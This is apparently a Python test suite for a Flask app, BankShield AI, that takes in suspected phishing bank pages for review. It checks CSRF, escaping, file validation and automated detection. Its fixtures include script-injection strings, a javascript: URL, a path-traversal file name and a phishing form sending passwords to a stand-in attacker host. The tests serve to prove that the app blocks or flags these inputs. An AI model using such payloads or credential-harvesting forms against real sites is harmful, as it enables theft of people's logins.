"""Automated tests for BankShield AI submission intake, storage, history, and reports."""

from __future__ import annotations

import base64
import io
import json
import re
import sqlite3
import sys
import tempfile
import unittest
from pathlib import Path

from PIL import Image

PROJECT_DIR = Path(__file__).resolve().parent.parent
if str(PROJECT_DIR) not in sys.path:
    sys.path.insert(0, str(PROJECT_DIR))

import app as bankshield  # noqa: E402


def make_image_bytes(fmt: str = "PNG", size: tuple[int, int] = (120, 80)) -> bytes:
    buf = io.BytesIO()
    img = Image.new("RGB", size, (34, 211, 238))
    img.save(buf, format=fmt)
    return buf.getvalue()


def extract_csrf(html: str) -> str:
    match = re.search(r'name="csrf-token"\s+content="([^"]+)"', html)
    assert match, "CSRF token meta tag missing"
    return match.group(1)


class BankShieldAppTests(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.tmp = Path(self._tmp.name)
        self.orig_upload = bankshield.app.config["UPLOAD_FOLDER"]
        self.orig_db = bankshield.app.config["DATABASE_PATH"]
        self.orig_testing = bankshield.app.config["TESTING"]

        bankshield.app.config["TESTING"] = True
        bankshield.app.config["UPLOAD_FOLDER"] = str(self.tmp / "uploads")
        bankshield.app.config["DATABASE_PATH"] = str(self.tmp / "test.db")
        bankshield.init_storage()
        self.client = bankshield.app.test_client()

        home_html = self.client.get("/").get_data(as_text=True)
        self.csrf = extract_csrf(home_html)
        self.ajax = {"X-Requested-With": "XMLHttpRequest", "X-CSRF-Token": self.csrf}

    def tearDown(self) -> None:
        bankshield.app.config["UPLOAD_FOLDER"] = self.orig_upload
        bankshield.app.config["DATABASE_PATH"] = self.orig_db
        bankshield.app.config["TESTING"] = self.orig_testing
        self._tmp.cleanup()

    def test_navigation_and_removed_comparison_routes(self) -> None:
        for route, expected_text in (
            ("/", "BankShield AI"),
            ("/dashboard", "Submit a Website"),
            ("/history", "Submission History"),
        ):
            res = self.client.get(route)
            self.assertEqual(res.status_code, 200, f"{route} failed")
            html = res.get_data(as_text=True)
            self.assertIn(expected_text, html)
            self.assertNotIn("Compare Uploaded Pages", html)
            self.assertNotIn("SSIM", html)
            self.assertNotIn("Difference Heatmap", html)
            self.assertEqual(res.headers.get("X-Content-Type-Options"), "nosniff")
            self.assertEqual(res.headers.get("X-Frame-Options"), "DENY")

        # Removed comparison endpoints must return 404 (or 405/404)
        self.assertEqual(self.client.post("/compare", data={"csrf_token": self.csrf}).status_code, 404)
        self.assertEqual(self.client.get("/api/comparisons").status_code, 404)
        self.assertEqual(self.client.get(f"/comparisons/{'0' * 32}/heatmap").status_code, 404)

    def test_full_submission_stats_report_view_and_downloads(self) -> None:
        # Initial stats are all zero
        init_stats = self.client.get("/api/stats").get_json()["stats"]
        self.assertEqual(init_stats["total_submissions"], 0)
        self.assertEqual(init_stats["pending_review"], 0)
        self.assertEqual(init_stats["screenshots_uploaded"], 0)
        self.assertEqual(init_stats["reports_stored"], 0)

        png_bytes = make_image_bytes("PNG", (160, 100))
        xss_html = b"<!DOCTYPE html><html><script>alert('inert')</script><body>Demo</body></html>"
        css_bytes = b"body { background: #0b1120; }"
        meta_bytes = json.dumps({"source": "email-intake"}).encode("utf-8")

        res = self.client.post(
            "/upload",
            data={
                "csrf_token": self.csrf,
                "submission_title": "Retail Intake <script>alert(1)</script>",
                "website_url": "https://sample-bank.example/login",
                "notes": "Reported by customer desk <b>urgent</b>.",
                "screenshot": (io.BytesIO(png_bytes), "login_capture.png"),
                "html_file": (io.BytesIO(xss_html), "../../evil.html"),
                "css_file": (io.BytesIO(css_bytes), "style.css"),
                "metadata_file": (io.BytesIO(meta_bytes), "meta.json"),
            },
            content_type="multipart/form-data",
            headers=self.ajax,
        )
        self.assertEqual(res.status_code, 201, res.get_data(as_text=True))
        payload = res.get_json()
        self.assertTrue(payload["ok"])
        batch = payload["batch"]
        self.assertEqual(batch["review_status"], "Pending review")
        self.assertEqual(batch["file_count"], 4)
        self.assertTrue(batch["has_screenshot"])

        # Stats updated in SQLite & API response
        stats = payload["stats"]
        self.assertEqual(stats["total_submissions"], 1)
        self.assertEqual(stats["pending_review"], 1)
        self.assertEqual(stats["screenshots_uploaded"], 1)
        self.assertEqual(stats["total_files"], 4)
        self.assertEqual(stats["reports_stored"], 1)

        # Verify SQLite tables directly
        conn = sqlite3.connect(bankshield.app.config["DATABASE_PATH"])
        conn.row_factory = sqlite3.Row
        batch_row = conn.execute("SELECT * FROM upload_batches WHERE id = ?", (batch["id"],)).fetchone()
        report_row = conn.execute("SELECT * FROM reports WHERE batch_id = ?", (batch["id"],)).fetchone()
        conn.close()
        self.assertIsNotNone(batch_row)
        self.assertEqual(batch_row["review_status"], "Pending review")
        self.assertIsNotNone(report_row)
        self.assertEqual(report_row["status"], "Pending review")

        # Home, Dashboard, History, and Report pages show Pending review and escape XSS
        for page_url in ("/", "/dashboard", "/history", batch["report_url"]):
            html = self.client.get(page_url).get_data(as_text=True)
            self.assertIn("Pending review", html)
            self.assertNotIn("<script>alert(1)</script>", html)
            self.assertNotIn("alert('inert')", html)
            self.assertIn("sample-bank.example", html)

        # Screenshot preview works; HTML preview is blocked
        files_by_cat = {f["category"]: f for f in batch["files"]}
        prev_res = self.client.get(files_by_cat["screenshot"]["preview_url"])
        self.assertEqual(prev_res.status_code, 200)
        self.assertEqual(prev_res.mimetype, "image/png")
        prev_res.close()
        self.assertEqual(self.client.get(f"/uploads/{files_by_cat['html']['id']}/preview").status_code, 404)

        # Uploaded HTML download is inert attachment + sandbox CSP
        dl_html = self.client.get(files_by_cat["html"]["download_url"])
        self.assertEqual(dl_html.status_code, 200)
        self.assertEqual(dl_html.mimetype, "application/octet-stream")
        self.assertEqual(dl_html.headers.get("Content-Security-Policy"), "sandbox")
        self.assertIn("attachment", dl_html.headers.get("Content-Disposition", ""))
        self.assertEqual(dl_html.data, xss_html)
        dl_html.close()

        # Report download JSON
        dl_json = self.client.get(batch["report_download_json_url"])
        self.assertEqual(dl_json.status_code, 200)
        self.assertIn("attachment", dl_json.headers.get("Content-Disposition", ""))
        self.assertEqual(dl_json.headers.get("X-Content-Type-Options"), "nosniff")
        self.assertEqual(dl_json.headers.get("Content-Security-Policy"), "sandbox")
        report_data = json.loads(dl_json.get_data(as_text=True))
        self.assertEqual(report_data["status"], "Pending review")
        self.assertEqual(report_data["submission_id"], batch["id"])
        self.assertEqual(report_data["file_count"], 4)

        # Report download TXT
        dl_txt = self.client.get(batch["report_download_txt_url"])
        self.assertEqual(dl_txt.status_code, 200)
        self.assertIn("attachment", dl_txt.headers.get("Content-Disposition", ""))
        txt_body = dl_txt.get_data(as_text=True)
        self.assertIn("BankShield AI", txt_body)
        self.assertIn("Pending review", txt_body)
        self.assertIn("login_capture.png", txt_body)

        # Unsupported report format returns 400
        bad_fmt = self.client.get(f"/reports/{batch['id']}/download?format=exe")
        self.assertEqual(bad_fmt.status_code, 400)

        # Removing a single file refreshes the stored SQLite report
        rm_res = self.client.post(
            files_by_cat["css"]["delete_url"],
            data={"csrf_token": self.csrf},
            headers=self.ajax,
        )
        self.assertEqual(rm_res.status_code, 200)
        updated_report = self.client.get(f"/api/reports/{batch['id']}").get_json()["report"]
        self.assertEqual(updated_report["file_count"], 3)

        # Deleting submission cascades report + files cleanup
        del_res = self.client.post(batch["delete_url"], data={"csrf_token": self.csrf}, headers=self.ajax)
        self.assertEqual(del_res.status_code, 200)
        after_stats = del_res.get_json()["stats"]
        self.assertEqual(after_stats["total_submissions"], 0)
        self.assertEqual(after_stats["reports_stored"], 0)
        self.assertEqual(after_stats["total_files"], 0)
        self.assertEqual(self.client.get(batch["report_url"]).status_code, 404)

    def test_validation_errors_and_csrf_protection(self) -> None:
        # Missing CSRF
        res = self.client.post("/upload", data={"website_url": "https://example.com"})
        self.assertEqual(res.status_code, 403)

        # Empty submission
        res = self.client.post("/upload", data={"csrf_token": self.csrf}, headers=self.ajax)
        self.assertEqual(res.status_code, 400)

        # Bad URL scheme
        res = self.client.post(
            "/upload",
            data={"csrf_token": self.csrf, "website_url": "javascript:alert(1)"},
            headers=self.ajax,
        )
        self.assertEqual(res.status_code, 400)

        # Title too long
        res = self.client.post(
            "/upload",
            data={
                "csrf_token": self.csrf,
                "website_url": "https://example.com",
                "submission_title": "T" * (bankshield.MAX_TITLE_LENGTH + 1),
            },
            headers=self.ajax,
        )
        self.assertEqual(res.status_code, 400)

        # Invalid extension, malformed JSON, empty file, disguised screenshot
        bad_files = [
            ("screenshot", b"<svg></svg>", "bad.svg"),
            ("screenshot", b"<html>fake</html>", "fake.png"),
            (
                "screenshot",
                base64.b64decode(
                    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+j2ioAAAAASUVORK5CYII="
                ),
                "broken.png",
            ),
            ("metadata_file", b"{bad json", "meta.json"),
            ("html_file", b"", "empty.html"),
            ("html_file", b"alert(1)", "evil.js"),
        ]
        for field, content, name in bad_files:
            res = self.client.post(
                "/upload",
                data={"csrf_token": self.csrf, field: (io.BytesIO(content), name)},
                content_type="multipart/form-data",
                headers=self.ajax,
            )
            self.assertEqual(res.status_code, 400, f"Should reject {field}={name}")

        # Oversized request (> 16 MB) -> 413
        big = b"x" * (bankshield.MAX_REQUEST_SIZE + 4096)
        res = self.client.post(
            "/upload",
            data={"csrf_token": self.csrf, "html_file": (io.BytesIO(big), "huge.html")},
            content_type="multipart/form-data",
            headers=self.ajax,
        )
        self.assertEqual(res.status_code, 413)

    def test_manual_review_persists_in_history_stats_and_reports(self) -> None:
        created = self.client.post("/upload", data={
            "csrf_token": self.csrf, "submission_title": "Review workflow",
            "website_url": "https://example.com",
        }, headers=self.ajax)
        self.assertEqual(created.status_code, 201)
        batch_id = created.get_json()["batch"]["id"]
        report = self.client.get(f"/api/reports/{batch_id}").get_json()["report"]
        self.assertEqual(report["automated_review"]["status"], "Limited evidence")
        self.assertIn("URL was not fetched", report["automated_review"]["summary"])
        review = self.client.post(f"/reports/{batch_id}/review", data={
            "csrf_token": self.csrf, "review_status": "Under review",
            "reviewer_name": "A Reviewer", "review_notes": "Check domain ownership.",
        }, headers=self.ajax)
        self.assertEqual(review.status_code, 200)
        self.assertEqual(review.get_json()["report"]["review_status"], "Under review")
        self.assertEqual(review.get_json()["stats"]["under_review"], 1)
        self.assertIn("Check domain ownership.", self.client.get("/history").get_data(as_text=True))
        self.assertIn("Under review", self.client.get(f"/reports/{batch_id}").get_data(as_text=True))
        json_report = json.loads(self.client.get(f"/reports/{batch_id}/download?format=json").get_data(as_text=True))
        self.assertEqual(json_report["reviewer_name"], "A Reviewer")
        self.assertEqual(json_report["review_notes"], "Check domain ownership.")
        self.assertTrue(json_report["reviewed_at"])
        self.assertIn("Check domain ownership.", self.client.get(f"/reports/{batch_id}/download?format=txt").get_data(as_text=True))

        # A fresh app storage initialization (same database) retains the review.
        bankshield.init_storage()
        persisted = self.client.get(f"/api/reports/{batch_id}").get_json()["report"]
        self.assertEqual(persisted["review_status"], "Under review")
        self.assertEqual(persisted["review_notes"], "Check domain ownership.")

    def test_automated_review_reports_evidence_from_submitted_html(self) -> None:
        page_html = b'''<!doctype html>
            <form action="https://collect.attacker.example/submit">
              <input type="password" name="password">
            </form>
            <script src="https://cdn.other.example/widget.js"></script>'''
        created = self.client.post(
            "/upload",
            data={
                "csrf_token": self.csrf,
                "submission_title": "Automated review fixture",
                "website_url": "https://bank.example/login",
                "html_file": (io.BytesIO(page_html), "page.html"),
            },
            content_type="multipart/form-data",
            headers=self.ajax,
        )
        self.assertEqual(created.status_code, 201, created.get_data(as_text=True))
        batch = created.get_json()["batch"]
        report_response = self.client.get(f"/api/reports/{batch['id']}")
        self.assertEqual(report_response.status_code, 200)
        automated = report_response.get_json()["report"]["automated_review"]
        codes = {finding["code"] for finding in automated["findings"]}
        self.assertEqual(automated["status"], "Indicators found")
        self.assertTrue(automated["analyzed_at"])
        self.assertIn("password_form_cross_origin", codes)
        self.assertIn("external_script", codes)
        self.assertTrue(any("page.html:" in finding["source"] for finding in automated["findings"]))
        self.assertIn("not fetched", " ".join(automated["limitations"]))
        self.assertEqual(created.get_json()["stats"]["automated_indicators_found"], 1)

    def test_standard_html_form_post_url_only(self) -> None:
        res = self.client.post(
            "/upload",
            data={
                "csrf_token": self.csrf,
                "submission_title": "URL Intake Check",
                "website_url": "https://portal-demo.example/signin",
            },
        )
        self.assertEqual(res.status_code, 201)
        html = res.get_data(as_text=True)
        self.assertIn("Pending review", html)
        self.assertIn("URL Intake Check", html)
        self.assertIn("View Report", html)


if __name__ == "__main__":
    unittest.main(verbosity=2)
